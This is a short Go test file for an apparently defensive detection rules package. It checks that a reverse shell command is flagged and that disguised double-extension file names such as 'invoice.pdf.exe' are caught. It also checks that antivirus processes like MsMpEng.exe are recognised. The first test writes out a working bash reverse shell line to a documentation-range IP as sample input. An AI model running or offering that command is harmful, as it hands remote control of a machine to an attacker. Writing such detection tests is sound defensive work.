package rules

import "testing"

func TestContentHits(t *testing.T) {
	shell := "bash -i >& /dev/tcp/203.0.113.50/4444 0>&1"
	if len(ContentHits(shell, "command")) == 0 {
		t.Errorf("reverse shell not flagged")
	}
	if n := len(ContentHits("ls -la ~/Documents && git status", "command")); n != 0 {
		t.Errorf("ordinary command flagged %d times", n)
	}
}

func TestDoubleExtension(t *testing.T) {
	for name, want := range map[string]bool{"invoice.pdf.exe": true, "photo.jpg.scr": true, "report.pdf": false, "archive.tar.gz": false} {
		if DoubleExtension(name) != want {
			t.Errorf("DoubleExtension(%q) != %v", name, want)
		}
	}
}

func TestIsSecurityTool(t *testing.T) {
	if !IsSecurityTool("MsMpEng.exe") && !IsSecurityTool("XProtect") {
		t.Error("a security tool wasn't recognised")
	}
	if IsSecurityTool("notepad.exe") {
		t.Error("notepad is not a security tool")
	}
}
